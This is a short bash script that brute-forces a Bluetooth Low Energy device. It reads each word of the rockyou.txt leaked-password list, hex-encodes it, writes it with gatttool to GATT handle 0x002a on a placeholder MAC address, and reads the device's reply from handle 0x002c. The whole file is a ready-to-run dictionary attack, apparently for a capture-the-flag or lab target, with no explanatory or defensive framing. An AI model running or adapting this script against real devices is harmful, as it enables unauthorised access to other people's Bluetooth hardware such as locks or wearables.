#!/bin/bash

MAC="<MAC>"

while IFS= read -r word; do
    # Convert word to hex
    hex=$(printf '%s' "$word" | xxd -p -c 256)

    echo -n "Trying: $word -> "

    # Write word to handle 0x002a
    gatttool -b "$MAC" --char-write-req -a 0x002a -n "$hex" >/dev/null 2>&1

    # Read handle 0x002c
    gatttool -b "$MAC" --char-read -a 0x002c |
        awk -F': ' '{print $2}' |
        xxd -r -p

    echo

done < rockyou.txt
